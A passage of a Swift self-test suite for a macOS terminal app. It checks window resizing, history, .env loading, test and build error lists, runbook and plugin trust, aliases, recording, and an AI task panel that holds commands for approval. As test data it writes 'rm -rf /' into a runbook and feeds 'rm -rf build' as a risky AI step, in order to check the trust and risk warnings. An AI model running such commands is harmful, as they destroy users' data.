                  "w=\(Int(w.frame.width)) follow=\(pane.followTop.map { "\(Int($0))" } ?? "bottom") bar top \(Int(pane.barTopForTest)) out bottom \(ob.map { "\(Int($0))" } ?? "nil") term \(Int(pane.surfaceView.frame.minY))-\(Int(pane.surfaceView.frame.maxY)) lines=\(text.count) tail=\(text.suffix(4).joined(separator: " ⏎ "))")
            let marks = pane.surfaceView.promptMarks()
            check("resize \(name): one prompt mark per command", marks.count <= 2,
                  "marks at rows " + marks.map { "\(Int(($0.y / max($0.height, 1)).rounded(.down)))#\($0.index)" }.joined(separator: ","))
            if Services.shared.config.commandSeparator != "none" {
                let rules = pane.blocksOverlay.separatorRules
                // Very narrow windows have no room left after the label, so no line is drawn.
                let narrow = pane.blocksOverlay.bounds.width < 500
                check("resize \(name): separator drawn to the edge", narrow ? rules.count <= 1 : rules.count == 1 && (rules.first?.startX ?? .infinity) < pane.blocksOverlay.bounds.width,
                      "rules=\(rules.map { "y\(Int($0.y)) x\(Int($0.startX))" }) width=\(Int(pane.blocksOverlay.bounds.width))")
            }
            await windowShot(w, "resize-\(name)")
        }
        await report("0-start")
        for (i, width) in [560.0, 400, 1200].enumerated() {
            w.setFrame(NSRect(x: f0.minX, y: f0.minY, width: width, height: f0.height), display: true)
            await sleep(1.5)
            await report("\(i + 1)-w\(Int(width))")
        }
        // Like dragging the corner: many small steps, then look right away and again once it settles.
        for k in 0..<30 {
            w.setFrame(NSRect(x: f0.minX, y: f0.minY, width: 450 + CGFloat(k) * 20, height: f0.height - CGFloat(k) * 4), display: true)
            await sleep(0.02)
        }
        await report("4-drag-now")
        await sleep(1.5)
        await report("5-drag-settled")
        // Taller and shorter.
        w.setFrame(NSRect(x: f0.minX, y: f0.minY, width: f0.width, height: 300), display: true)
        await sleep(1.5)
        await report("6-short")
        w.setFrame(f0, display: true)
        await sleep(1.5)
        await report("7-back")
        let back = pane.surfaceView.viewportText() ?? ""
        check("growing the window brings back lines a smaller one pushed up", back.contains("first line") && back.contains("printf"),
              String(back.prefix(160)).replacingOccurrences(of: "\n", with: " ⏎ "))
        // The command's block bar covers its output again.
        check("the command's block is drawn after resizing", pane.blocksOverlay.blocks.contains { $0.info?.command.hasPrefix("printf") == true })
    }

    /// A real screenshot of a window (what people see, unlike cacheDisplay).
    @MainActor
    static func windowShot(_ w: NSWindow?, _ name: String) async {
        guard let w else { return }
        w.displayIfNeeded()
        await sleep(0.4)
        let path = shotDir + "/\(name).png"
        for attempt in 0..<3 {
            if attempt > 0 { await sleep(0.8) }
            let p = Process()
            p.executableURL = URL(fileURLWithPath: "/usr/sbin/screencapture")
            p.arguments = ["-x", "-o", "-l\(w.windowNumber)", path]
            try? p.run()
            p.waitUntilExit()
            if FileManager.default.fileExists(atPath: path) { return }
        }
    }

    /// History window screenshots on a realistic throwaway history.
    @MainActor
    static func historyShots(_ pane: PaneView) async {
        let dir = NSTemporaryDirectory() + "anser-st-history"
        try? FileManager.default.createDirectory(atPath: dir, withIntermediateDirectories: true)
        let hpath = dir + "/shots.sqlite"
        for sfx in ["", "-wal", "-shm"] { try? FileManager.default.removeItem(atPath: hpath + sfx) }
        let hs = HistoryStore(path: hpath)
        let home = NSHomeDirectory()
        let folders = [home + "/dev-library/anser", home + "/dev-library/reqorb", home + "/dev-library/captode", home]
        let cmds: [(String, Int, Int, Int)] = [  // command, runs, folder, failures
            ("git status", 120, 0, 0), ("swift build", 45, 0, 6), ("bash scripts/build-app.sh debug", 30, 0, 2), ("swift test", 25, 0, 3),
            ("npm run dev", 40, 1, 1), ("npm test", 22, 1, 4), ("git push", 18, 1, 1), ("git commit -m \"wip\"", 15, 1, 0),
            ("ls -la", 60, 3, 0), ("pwd", 12, 3, 0), ("gti status", 2, 0, 2), ("sl", 1, 3, 1), ("npm run biuld", 1, 1, 1),
            ("docker compose up -d", 9, 2, 1), ("ffmpeg -i in.mov -vf scale=1280:-2 out.mp4", 4, 2, 0), ("open .", 14, 2, 0),
            ("git log --oneline --graph -20", 11, 0, 0), ("cd ~/dev-library", 30, 3, 0), ("brew upgrade", 3, 3, 1), ("kubectl get pods -A", 2, 3, 2),
        ]
        var day = 0.0
        for (c, runs, f, fails) in cmds {
            for i in 0..<runs {
                let at = Date().addingTimeInterval(-Double(i) * 86400 * 0.7 - day)
                let id = hs.recordStart(command: c, cwd: folders[f], session: "st", branch: f < 2 ? "main" : nil, at: at)
                hs.recordFinish(id: id, exitCode: i < fails ? (["gti status", "sl"].contains(c) ? 127 : 1) : 0, duration: Double(c.count % 7) + 0.4)
                if i == 0 { hs.saveOutput("line one of output\nline two\n" + (fails > 0 ? "error: something failed" : "done"), forHistoryID: id) }
            }
            day += 1800
        }
        let he = HistoryEditorWindowController.shared
        he.storeOverride = hs
        he.window?.setContentSize(NSSize(width: 900, height: 680))
        he.show(for: pane)
        _ = await wait(8) { he.all.count == cmds.count }
        await sleep(0.5)
        await windowShot(he.window, "history-none")
        he.select(where: { $0.c.command == "swift build" }, add: false)
        await windowShot(he.window, "history-one")
        he.select(where: { $0.c.command == "npm test" }, add: false)
        if let sv = he.insights.subviews.first as? NSScrollView, let doc = sv.documentView { doc.scroll(NSPoint(x: 0, y: 260)) }
        await windowShot(he.window, "history-one-scrolled")
        he.select(where: { $0.c.command.hasPrefix("npm") }, add: false)
        await windowShot(he.window, "history-several")
        he.setFilterForTests(.mistakes)
        await windowShot(he.window, "history-mistakes")
        check("history shots taken", FileManager.default.fileExists(atPath: shotDir + "/history-none.png"))
        he.close()
        he.storeOverride = nil
    }

    private static func check(_ name: String, _ ok: Bool, _ detail: String = "") {
        lines.append("\(ok ? "PASS" : "FAIL")  \(name)\(detail.isEmpty ? "" : "  — \(detail)")")
        // Memory: the highest seen since the previous check (memory.txt next to the results).
        memoryLog.append(String(format: "%5.0f MB peak · %5.0f MB now   %@", Double(memorySampler.takePeak()) / 1_048_576,
                                Double(MemoryUse.footprint().current) / 1_048_576, name))
    }
    /// Whether windows can be seen and made key: not with the screen locked, asleep or the window covered.
    static var screenUsable: Bool {
        let d = CGSessionCopyCurrentDictionary() as? [String: Any]
        if (d?["CGSSessionScreenIsLocked"] as? Bool) == true { return false }
        if CGDisplayIsAsleep(CGMainDisplayID()) != 0 { return false }
        return NSApp.windows.contains { $0.isVisible && $0.occlusionState.contains(.visible) }
    }
    /// A check that needs the window on screen (key, drawing): with the screen locked it is
    /// reported as skipped, not failed, so a run's FAILs are real.
    static func checkOnScreen(_ name: String, _ ok: Bool, _ detail: String = "") {
        if !ok, !screenUsable { lines.append("SKIP  \(name)  — needs the screen unlocked and the window in view\(detail.isEmpty ? "" : " (\(detail))")"); return }
        check(name, ok, detail)
    }
    /// A measurement line (not a pass or fail).
    static func note(_ text: String) { lines.append("INFO  " + text) }
    static func pass(_ name: String) { check(name, true) }
    static func fail(_ name: String, _ detail: String = "") { check(name, false, detail) }
    private static var memoryLog: [String] = []
    private static let memorySampler = MemorySampler()

    private static func finish() {
        // Keep the user's history clean.
        let h = Services.shared.history
        for c in h.search("", scope: .all, limit: 100000).map(\.0.command)
        where c.contains("anser-selftest") || c.contains("ANSER_SELFTEST") {
            h.delete(command: c)
        }
        // End the test's shells (its own helper, never yours): the script may stop the app before it quits normally.
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_HOLD"] == nil { SessionHost.shared.request(["cmd": "endAll"], timeout: 1) }
        try? memoryLog.joined(separator: "\n").write(toFile: (out as NSString).deletingLastPathComponent + "/memory.txt", atomically: true, encoding: .utf8)
        try? lines.joined(separator: "\n").appending("\n").write(toFile: out, atomically: true, encoding: .utf8)
        // ANSER_SELFTEST_HOLD keeps the app open afterwards, for inspecting memory.
        if ProcessInfo.processInfo.environment["ANSER_SELFTEST_HOLD"] != nil { return }
        NSApp.terminate(nil)
    }

    @MainActor
    static func wait(_ timeout: Double, _ cond: () -> Bool) async -> Bool {
        let start = Date()
        while !cond() {
            if Date().timeIntervalSince(start) > timeout { return false }
            try? await Task.sleep(nanoseconds: 50_000_000)
        }
        return true
    }

    /// Folder for UI snapshots, next to the results file.
    static var shotDir: String { (out as NSString).deletingLastPathComponent }

    @MainActor
    static func snap(_ pane: PaneView, _ name: String, full: Bool = false) {
        pane.snapshotBar(to: shotDir + "/bar-\(name).png", includeTerminalArea: full)
    }

    static func allSubviews(_ v: NSView) -> [NSView] { v.subviews + v.subviews.flatMap(allSubviews) }

    @MainActor
    static func snapView(_ v: NSView, _ name: String) {
        v.layoutSubtreeIfNeeded()
        guard let rep = v.bitmapImageRepForCachingDisplay(in: v.bounds) else { return }
        v.cacheDisplay(in: v.bounds, to: rep)
        try? rep.representation(using: .png, properties: [:])?.write(to: URL(fileURLWithPath: shotDir + "/\(name).png"))
    }

    @MainActor
    static func sleep(_ s: Double) async { try? await Task.sleep(nanoseconds: UInt64(s * 1e9)) }

    /// Types text into the editor the way keystrokes do.
    @MainActor
    private static func type(_ pane: PaneView, _ text: String) {
        pane.window?.makeFirstResponder(pane.editor)
        for ch in text { pane.editor.insertText(String(ch), replacementRange: pane.editor.selectedRange()) }
    }

    // MARK: Newer feature checks (separate functions keep the compiler fast)

    @MainActor
    private static func workToolChecks(_ pane: PaneView, _ wc: TerminalWindowController, live: String, tmp: String) async {
        let s = pane.session
        var ok = false
        // Work tools: failed tests, "when done", file watching, project env, runbooks, containers, AI tasks, project plugins.
        FileTrust.testDefaults = ScratchDefaults.make("anser-selftest-trust")
        ProjectEnvPrefs.file = URL(fileURLWithPath: live + "/project-env.json")
        let wt = live + "/work"
        let fm = FileManager.default
        try? fm.removeItem(atPath: wt)
        try? fm.createDirectory(atPath: wt + "/anser-selftest/tests", withIntermediateDirectories: true)
        try? fm.createDirectory(atPath: wt + "/.git", withIntermediateDirectories: true)
        try? fm.createDirectory(atPath: wt + "/tests", withIntermediateDirectories: true)
        try? (Array(repeating: "x = 1", count: 10).joined(separator: "\n") + "\n").write(toFile: wt + "/tests/test_x.py", atomically: true, encoding: .utf8)
        try? """
        #!/bin/sh
        if [ "$1" != "-q" ]; then echo "1 passed"; exit 0; fi
        echo "=================== FAILURES ==================="
        echo "___________________ test_add ___________________"
        echo "tests/test_x.py:7: AssertionError"
        echo "FAILED tests/test_x.py::test_add - assert 3 == 4"
        exit 1
        """.write(toFile: wt + "/anser-selftest/pytest", atomically: true, encoding: .utf8)
        chmod(wt + "/anser-selftest/pytest", 0o755)
        try? "ST_FOO=from-dotenv\nPATH=/nope\n".write(toFile: wt + "/.env", atomically: true, encoding: .utf8)
        pane.run("cd \(ShellLexer.escape(wt)) # anser-selftest")
        _ = await wait(5) { s.atPrompt && s.cwd.hasSuffix("/work") }
        await sleep(0.4)

        // Project environment: offered on cd, loaded silently, unloaded on leaving.
        check("the shell can load project environments", s.capabilities.contains("load"), s.capabilities.joined(separator: ","))
        ok = await wait(3) { pane.envOffer?.dotenvFiles == [".env"] }
        pane.refreshBar()
        check("a project's .env is offered on cd", ok && pane.envChip.text.contains(".env"), pane.envChip.text)
        if let offer = pane.envOffer { pane.loadProjectEnv(offer) }
        _ = await wait(3) { pane.envLoaded != nil }
        await sleep(0.4)
        pane.run("printf '%s|%s' \"$ST_FOO\" \"$PATH\" > env.out # anser-selftest")
        ok = await wait(6) { ((try? String(contentsOfFile: wt + "/env.out", encoding: .utf8)) ?? "").hasPrefix("from-dotenv|") }
        let envOut = (try? String(contentsOfFile: wt + "/env.out", encoding: .utf8)) ?? ""
        check("loading a .env sets its values without typing a command", ok && !s.blocks.contains { $0.command.contains("ST_FOO=") }, envOut)
        check("a .env can't change PATH", !envOut.contains("/nope"))
        pane.run("cd .. # anser-selftest")
        _ = await wait(5) { s.atPrompt && !s.cwd.hasSuffix("/work") }
        ok = await wait(3) { pane.envLoaded == nil }
        await sleep(0.4)
        pane.run("printf '[%s]' \"$ST_FOO\" > \(ShellLexer.escape(wt))/env2.out # anser-selftest")
        _ = await wait(6) { fm.fileExists(atPath: wt + "/env2.out") }
        check("leaving the project unloads its values", ok && ((try? String(contentsOfFile: wt + "/env2.out", encoding: .utf8)) ?? "") == "[]",
              (try? String(contentsOfFile: wt + "/env2.out", encoding: .utf8)) ?? "none")
        ProjectEnvPrefs.set(wt, "never")
        pane.run("cd \(ShellLexer.escape(wt)) # anser-selftest")
        _ = await wait(5) { s.atPrompt && s.cwd.hasSuffix("/work") }
        await sleep(0.3)
        check("“don't offer here” is remembered", pane.envOffer == nil && pane.envLoaded == nil)

        // Failed tests: listed after a failing run, opened at the line, re-run until they pass.
        pane.run("./anser-selftest/pytest -q")
        ok = await wait(8) { pane.testReport?.report.failures.count == 1 }
        pane.refreshBar()
        check("failed tests are listed after a test run", ok && pane.testsChip.text == "1 test failed", pane.testsChip.text)
        if let (r, cmd, cwd) = pane.testReport, let f = r.failures.first {
            let re = TestFailures.rerunCommand(f, runner: r.runner, original: cmd) ?? ""
            check("a failed test can be re-run on its own", re == "./anser-selftest/pytest tests/test_x.py::test_add", re)
            pane.openTestLocation(f, cwd: cwd)
            check("a failed test opens at its line", pane.lastOpenedLink?.path.hasSuffix("tests/test_x.py") == true && pane.lastOpenedLink?.line == 7,
                  "\(String(describing: pane.lastOpenedLink))")
            check("the failed tests menu lists them", pane.failedTestsMenu()?.items.contains { $0.title == "test_add" } == true)
            pane.rerunTests([f], command: re, cwd: cwd)
            ok = await wait(8) { pane.testReport == nil }
            check("re-running a fixed test clears the list", ok)
        } else {
            check("a failed test can be re-run on its own", false, "no report")
        }

        // Build errors: listed after a failing build, opened at the line and column, cleared when it builds.
        try? fm.createDirectory(atPath: wt + "/src", withIntermediateDirectories: true)
        try? (Array(repeating: "let x = 1", count: 20).joined(separator: "\n") + "\n").write(toFile: wt + "/src/app.ts", atomically: true, encoding: .utf8)
        try? """
        #!/bin/sh
        if [ -f fixed.flag ]; then exit 0; fi
        echo "src/app.ts(12,5): error TS2322: Type 'string' is not assignable to type 'number'."
        echo "src/app.ts:3:1 - error TS2304: Cannot find name 'foo'."
        echo ""
        echo "Found 2 errors in the same file, starting at: src/app.ts:3"
        exit 2
        """.write(toFile: wt + "/anser-selftest/tsc", atomically: true, encoding: .utf8)
        chmod(wt + "/anser-selftest/tsc", 0o755)
        pane.run("./anser-selftest/tsc --noEmit")
        ok = await wait(8) { pane.buildReport?.report.problems.count == 2 }
        pane.refreshBar()
        check("build errors are listed after a failing build", ok && pane.problemsChip.text == "2 errors", pane.problemsChip.text)
        if let (r, _, cwd) = pane.buildReport, let p = r.problems.first {
            pane.openProblem(p, cwd: cwd)
            check("a build error opens at its line", pane.lastOpenedLink?.path.hasSuffix("src/app.ts") == true && pane.lastOpenedLink?.line == 12,
                  "\(String(describing: pane.lastOpenedLink))")
            check("the build errors menu lists them", pane.problemsMenu()?.items.contains { $0.title.hasPrefix("app.ts:12") } == true)
        }
        check("failed tests don't show as build errors", pane.testReport == nil || pane.testReport?.command != pane.buildReport?.command)
        try? "".write(toFile: wt + "/fixed.flag", atomically: true, encoding: .utf8)
        pane.run("./anser-selftest/tsc --noEmit")
        ok = await wait(8) { pane.buildReport == nil }
        pane.refreshBar()
        check("a passing build clears the errors", ok && pane.problemsChip.text.isEmpty, pane.problemsChip.text)

        // When this finishes: run next, but only if it worked.
        pane.run("sleep 1 # anser-selftest")
        _ = await wait(3) { s.running != nil }
        pane.afterSteps = [.run("echo after-ran # anser-selftest", onlyIfSucceeded: true)]
        pane.refreshBar()
        check("the next command shows while one runs", pane.afterChip.text.contains("after-ran"), pane.afterChip.text)
        ok = await wait(8) { s.atPrompt && s.blocks.last?.command.contains("after-ran") == true }
        check("a command can run when the current one finishes", ok)
        pane.run("sleep 0.5; false # anser-selftest")
        _ = await wait(3) { s.running != nil }
        pane.afterSteps = [.run("echo should-not-run # anser-selftest", onlyIfSucceeded: true)]
        _ = await wait(6) { s.atPrompt && s.blocks.last?.command.contains("false") == true }
        await sleep(0.6)
        check("“if it succeeds” doesn't run after a failure", !s.blocks.contains { $0.command.contains("should-not-run") } && pane.afterSteps.isEmpty)

        // Re-run when files change (not for build output or dependencies).
        pane.run("echo watch-ran # anser-selftest")
        _ = await wait(5) { s.atPrompt && s.blocks.last?.command.contains("watch-ran") == true }
        pane.toggleWatch()
        check("watching starts for the last command", pane.fileWatch?.command.contains("watch-ran") == true && pane.watchChip.text.contains("watching"))
        await sleep(0.8)
        let watchBefore = s.blocks.filter { $0.command.contains("watch-ran") }.count
        try? "changed".write(toFile: wt + "/src-file.txt", atomically: true, encoding: .utf8)
        ok = await wait(8) { s.atPrompt && s.blocks.filter { $0.command.contains("watch-ran") }.count == watchBefore + 1 }
        check("a file change re-runs the watched command", ok && pane.fileWatch?.runs == 1, "runs=\(pane.fileWatch?.runs ?? -1)")
        await sleep(1.2)
        try? fm.createDirectory(atPath: wt + "/node_modules", withIntermediateDirectories: true)
        try? "x".write(toFile: wt + "/node_modules/dep.js", atomically: true, encoding: .utf8)
        await sleep(1.5)
        check("changes in node_modules don't trigger a run", pane.fileWatch?.runs == 1)
        pane.stopWatching()
        check("watching stops", pane.fileWatch == nil && pane.watchChip.text.isEmpty)

        // Runbooks: steps run one by one and are ticked off; untrusted project runbooks ask first.
        try? fm.createDirectory(atPath: wt + "/.anser/runbooks", withIntermediateDirectories: true)
        try? """
        # St runbook

        ## One
        ```sh
        echo rb-one # anser-selftest
        ```

        ## Two
        ```sh
        echo rb-{{word:two}} # anser-selftest
        ```

        ## Three
        ```sh
        false # anser-selftest
        ```
        """.write(toFile: wt + "/.anser/runbooks/st.md", atomically: true, encoding: .utf8)
        let rbs = Runbook.load(cwd: wt)
        check("project runbooks are found", rbs.first?.title == "St runbook" && rbs.first?.steps.count == 3 && rbs.first?.source == .project)
        if let rb = rbs.first {
            check("a project runbook starts untrusted", !FileTrust.runbooks.isTrusted(rb))
            FileTrust.runbooks.trust(rb)
            let rw = RunbookWindowController.show(rb, pane: pane)
            rw?.run(step: 0)
            ok = await wait(8) { if case .ok = rw?.states[0] { return true } else { return false } }
            check("a runbook step runs and is ticked off", ok, "\(String(describing: rw?.states))")
            rw?.run(step: 2)
            ok = await wait(8) { if case .failed = rw?.states[2] { return true } else { return false } }
            check("a failing runbook step is marked failed", ok, "\(String(describing: rw?.states))")
            check("the next step is the first one not done", rw?.nextStep == 1)
            rw?.close()
            try? "# changed\n```sh\nrm -rf / # anser-selftest\n```\n".write(toFile: wt + "/.anser/runbooks/st.md", atomically: true, encoding: .utf8)
            check("changing a project runbook asks for trust again", Runbook.load(cwd: wt).first.map { !FileTrust.runbooks.isTrusted($0) } == true)
        }
        let panelWasOpen = wc.notebookPanelVisible
        if !panelWasOpen { wc.toggleNotebookPanel() }
        wc.notebookPanel.reload()
        let runbooksInPanel: Int = wc.notebookPanel.runbookCount
        check("runbooks show in the Saved panel", runbooksInPanel >= 1, "\(runbooksInPanel)")
        if !panelWasOpen { wc.toggleNotebookPanel() }

        // Containers in the sidebar (test data instead of Docker).
        ContainerMonitor.shared.testContainers = [Containers.Container(id: "1", name: "st-db", image: "postgres", status: "Up 1 minute", state: "running", ports: "0.0.0.0:5432->5432/tcp")]
        wc.sidebar.refresh(for: pane)
        ok = await wait(4) { wc.sidebar.sectionTitles.contains("CONTAINERS · 1") }
        check("running containers show in the sidebar", ok, wc.sidebar.sectionTitles.joined(separator: ", "))
        ContainerMonitor.shared.testContainers = nil

        // A tunnel to a host that doesn't exist fails and says so (and is retried a few times first).
        let badTunnel = SSHTunnel(name: "st", host: "anser-selftest.invalid", localPort: 47999, remotePort: 22)
        TunnelManager.shared.start(badTunnel)
        ok = await wait(8) {
            switch TunnelManager.shared.state(badTunnel) { case .retrying, .failed: return true; default: return false }
        }
        check("a broken tunnel reports why", ok, "\(TunnelManager.shared.state(badTunnel))")
        TunnelManager.shared.stop(badTunnel)
        check("uploads are only offered in ssh tabs", !pane.offerUpload([wt + "/env.out"]))

        // AI task: a proposed command waits for you, runs, and its result goes back for the next step.
        let doneJSON = #"{"content":[{"type":"text","text":"DONE: Printed the greeting."}],"stop_reason":"end_turn","model":"test"}"#
        Services.shared.aiOverride = AIHelp(apiKey: { "test" }, transport: { _ in (200, Data(doneJSON.utf8)) })
        AgentPanel.show(for: pane)
        if let ap = AgentPanel.forTests(pane) {
            ap.setGoalForTests("print a greeting")
            ap.received(.run(command: "rm -rf build # anser-selftest", why: "clean"))
            check("a risky AI step is flagged", ap.riskText?.contains("deletes") == true)
            ap.received(.run(command: "echo agent-step # anser-selftest", why: "Say hello."))
            check("the AI's command waits for approval", ap.proposedCommand.contains("agent-step") && !s.blocks.contains { $0.command.contains("agent-step") })
            ap.runTapped()
            ok = await wait(10) { ap.transcriptText.contains("Done: Printed the greeting.") }
            check("after a step runs, the AI gets its result and finishes", ok && s.blocks.last?.command.contains("agent-step") == true, ap.transcriptText)
            ap.close()
        } else {
            check("the AI task panel opens", false)
        }
        Services.shared.aiOverride = nil

        // Project plugins (trusted first), plugin settings, starter plugins.
        let teamDir = wt + "/.anser/plugins/team"
        try? fm.createDirectory(atPath: teamDir, withIntermediateDirectories: true)
        try? """
        {"name": "Team", "chips": [{"id": "greet", "script": "echo \\"team-$ANSER_SETTING_GREETING\\""}],
         "settings": [{"key": "greeting", "title": "Greeting", "default": "default"}]}
        """.write(toFile: teamDir + "/plugin.json", atomically: true, encoding: .utf8)
        PluginHost.shared.reload()
        pane.refreshBar()
        check("a repo's plugins wait for trust", PluginHost.shared.untrusted(for: pane).count == 1 && pane.pluginChipViews.contains { $0.text == "1 project plugin" },
              pane.pluginChipViews.map(\.text).joined(separator: ","))
        if let tp = PluginHost.shared.untrusted(for: pane).first { FileTrust.plugins.trust(tp) }
        PluginHost.shared.settingsOverride = ["project:" + teamDir: ["greeting": "from-settings"]]
        PluginHost.shared.reload()
        ok = await wait(6) { PluginHost.shared.chips(for: pane).contains { $0.chip.text == "team-from-settings" } }
        check("a trusted project plugin runs, with its settings", ok, PluginHost.shared.chips(for: pane).map(\.chip.text).joined(separator: ","))
        PluginHost.shared.settingsOverride = nil
        let starterDir = live + "/starter-plugins"
        try? fm.removeItem(atPath: starterDir)
        PluginHost.directory = starterDir
        PluginHost.shared.enabledOverride = []
        if let node = PluginGallery.items.first(where: { $0.id == "node-version" }) { PluginHost.shared.installStarter(node) }
        check("a starter plugin installs and turns on", PluginHost.shared.plugins.map(\.id) == ["node-version"] && PluginHost.shared.enabledIDs == ["node-version"])
        PluginHost.shared.enabledOverride = nil
        PluginHost.directory = PluginRegistry.defaultDirectory
        PluginHost.shared.reload()
        FileTrust.testDefaults = nil
        ScratchDefaults.discard("anser-selftest-trust")
        pane.run("cd \(ShellLexer.escape(tmp)) # anser-selftest")
        _ = await wait(5) { s.atPrompt }

        _ = ok
    }

    @MainActor
    private static func habitChecks(_ pane: PaneView, _ wc: TerminalWindowController, live: String, tmp: String) async {
        let s = pane.session
        var ok = false
        // Aliases: added in Anser, live in an open tab, removed again; habit tips; log viewer; recording a tab.
        let hab = live + "/habits"
        try? FileManager.default.removeItem(atPath: hab)
        try? FileManager.default.createDirectory(atPath: hab, withIntermediateDirectories: true)
        AliasManager.fileURL = URL(fileURLWithPath: hab + "/aliases.json")
        RecordingStore.directory = URL(fileURLWithPath: hab + "/recordings")
        pane.run("cd \(ShellLexer.escape(hab)) # anser-selftest")
        _ = await wait(5) { s.atPrompt && s.cwd.hasSuffix("/habits") }
        var book = AliasBook()
        book.set(AnserAlias(name: "anserst", command: "echo alias-works-anser-selftest"))
        check("an alias saves", AliasManager.save(book) && FileManager.default.fileExists(atPath: hab + "/aliases.sh"))
        await sleep(0.4)
        pane.run("anserst > alias.out # anser-selftest")
        ok = await wait(6) { ((try? String(contentsOfFile: hab + "/alias.out", encoding: .utf8)) ?? "").contains("alias-works") }
        check("a new alias works in an open tab right away", ok)
        AliasesWindowController.shared.show(for: pane)
        check("the alias manager lists it", AliasesWindowController.shared.rows.contains { if case let .mine(a) = $0 { return a.name == "anserst" } else { return false } })
        AliasesWindowController.shared.close()
        pane.run("echo alias-works-anser-selftest")
        ok = await wait(6) { pane.aliasTip?.existing == true }
        pane.refreshBar()
        check("typing an alias's full command shows a tip", ok && pane.aliasChip.text.contains("anserst"), pane.aliasChip.text)
        book.remove("anserst")
        AliasManager.save(book)
        await sleep(0.4)
        pane.run("type anserst >/dev/null 2>&1 || echo gone > alias2.out # anser-selftest")
        ok = await wait(6) { FileManager.default.fileExists(atPath: hab + "/alias2.out") }
        check("a deleted alias is gone from open tabs", ok)
        check("alias names are checked", AliasStore.problem(name: "rm -rf", command: "x") != nil)

        // Log viewer: levels, filters, errors.
        pane.run("printf '%s\\n' 'INFO server start' '{\"level\":\"error\",\"msg\":\"db down\",\"code\":5}' 'WARN slow query' '    at frame one' # anser-selftest")
        _ = await wait(6) { s.atPrompt && s.blocks.last?.command.contains("server start") == true }
        await sleep(0.6)
        pane.openLogViewer()
        if let lv = LogViewerWindowController.forTests(pane) {
            lv.poll()
            check("the log viewer reads levels", lv.lines.count == 4 && lv.errorCount == 1, "\(lv.lines.map { "\($0.level.label):\($0.message)" })")
            lv.setFilterForTests(level: 3, search: "")
            check("the log viewer can show only errors (with the lines that follow them)", lv.shownText.contains("db down") && !lv.shownText.contains("server start"), lv.shownText)
            lv.setFilterForTests(level: 0, search: "slow")
            check("the log viewer searches", lv.shownText.contains("slow query") && !lv.shownText.contains("db down"))
            lv.close()
        } else {
            check("the log viewer opens", false)
        }
        pane.run("tail -f /dev/null # anser-selftest")
        _ = await wait(4) { s.running != nil }
        pane.refreshBar()
        check("following a log offers the log view", pane.logChip.text == "Log view", pane.logChip.text)
        pane.sendControl("c")
        _ = await wait(5) { s.atPrompt }

        // Recording a tab and replaying it.
        pane.startRecording()
        pane.refreshBar()
        check("recording shows in the status row", pane.recChip.text.hasPrefix("REC"))
        pane.run("echo rec-demo-$((40+2)) # anser-selftest")
        _ = await wait(6) { s.atPrompt && s.blocks.last?.command.contains("rec-demo") == true }
        await sleep(0.6)
        let recURL = pane.stopRecording()
        let rec = recURL.flatMap { try? TabRecording.decode(Data(contentsOf: $0)) }
        check("a recording is saved with its frames and commands", (rec?.frames.count ?? 0) > 1 && rec?.marks.contains { $0.label.contains("rec-demo") } == true,
              "frames=\(rec?.frames.count ?? -1) marks=\(rec?.marks.map(\.label) ?? [])")
        if let rw = ReplayWindowController.forTests() {
            rw.seek(to: rw.recording.duration)
            check("the replay shows the recorded screen", rw.screenText.contains("rec-demo-42"))
            rw.close()
        } else {
            check("the replay window opens", false)
        }
        check("a recording exports for asciinema", rec.map { $0.asciicast().contains("\"version\":2") } == true)
        pane.run("cd \(ShellLexer.escape(tmp)) # anser-selftest")
        _ = await wait(5) { s.atPrompt }

        // History editor: on a throwaway history, never your real one.
        let hpath = live + "/edit-history.sqlite"
        for sfx in ["", "-wal", "-shm"] { try? FileManager.default.removeItem(atPath: hpath + sfx) }
        let hs = HistoryStore(path: hpath)
        for i in 0..<12 { hs.recordStart(command: "git status --short", cwd: tmp, session: "st", at: Date().addingTimeInterval(Double(-i))) }
        let typoID = hs.recordStart(command: "gti status", cwd: tmp, session: "st")
        hs.recordFinish(id: typoID, exitCode: 127, duration: 0.01)
        hs.recordStart(command: "sl -la", cwd: tmp, session: "st")
        hs.recordStart(command: "pwd", cwd: tmp, session: "st")
        let he = HistoryEditorWindowController.shared
        he.storeOverride = hs
        he.show(for: pane)
        ok = await wait(8) { he.all.count == 4 }
        check("the history editor lists every command", ok, "\(he.all.count)")
        he.selectMistakesTapped()
        let picked: Set<String> = Set(he.selectedCommands)
        check("Select Mistakes picks the typos", picked == Set(["gti status", "sl -la"]), he.selectedCommands.joined(separator: ", "))
        he.selectBasicTapped()
        check("Select Basic picks commands like pwd", he.selectedCommands == ["pwd"], he.selectedCommands.joined(separator: ", "))
        he.selectMistakesTapped()
        he.delete(he.selectedCommands)
        let typoGone: Bool = hs.stats(for: "gti status") == nil
        let typo2Gone: Bool = hs.stats(for: "sl -la") == nil
        let leftCount: Int = he.all.count
        check("several commands delete at once", leftCount == 2 && typoGone && typo2Gone)
        var compacted: HistoryStore.CompactResult?
        he.compact(.init(keepRunsPerCommand: 3)) { compacted = $0 }
        ok = await wait(8) { compacted != nil }
        let keptRuns: Int = hs.stats(for: "git status --short")?.count ?? -1
        let removedRuns: Int = compacted?.runsRemoved ?? -1
        check("compacting trims old runs", ok && keptRuns == 3 && removedRuns == 9, "kept=\(keptRuns) removed=\(removedRuns)")
        he.close()
        he.storeOverride = nil

        _ = ok
    }

    @MainActor
    private static func moreToolChecks(_ pane: PaneView, _ wc: TerminalWindowController, live: String, tmp: String) async {
        let s = pane.session
        var ok = false
        let fm = FileManager.default
        let dir = live + "/more"
        try? fm.removeItem(atPath: dir)
        try? fm.createDirectory(atPath: dir, withIntermediateDirectories: true)
        pane.run("cd \(ShellLexer.escape(dir)) # anser-selftest")
        _ = await wait(5) { s.atPrompt && s.cwd.hasSuffix("/more") }

        // "Last time this failed, you ran…"
        for c in ["test -f fixed.flag # anser-selftest", "touch fixed.flag # anser-selftest", "test -f fixed.flag # anser-selftest",
                  "rm fixed.flag # anser-selftest", "test -f fixed.flag # anser-selftest"] {
            pane.run(c)
            let n = s.blocks.count
            _ = await wait(5) { s.atPrompt && s.blocks.count > n - 1 && s.blocks.last?.command == c }
            await sleep(0.3)
        }
        ok = await wait(5) { pane.fixHint != nil }
        pane.refreshBar()
        let hintSteps: [String] = pane.fixHint?.steps ?? []
        check("a repeated failure shows what fixed it last time", ok && hintSteps == ["touch fixed.flag # anser-selftest"] && pane.hintChip.text.hasPrefix("Last time"),
              hintSteps.joined(separator: " | "))

        // Watching a command's output in the background.
        OutputWatchManager.shared.notify = false
        try? "one".write(toFile: dir + "/counter.txt", atomically: true, encoding: .utf8)
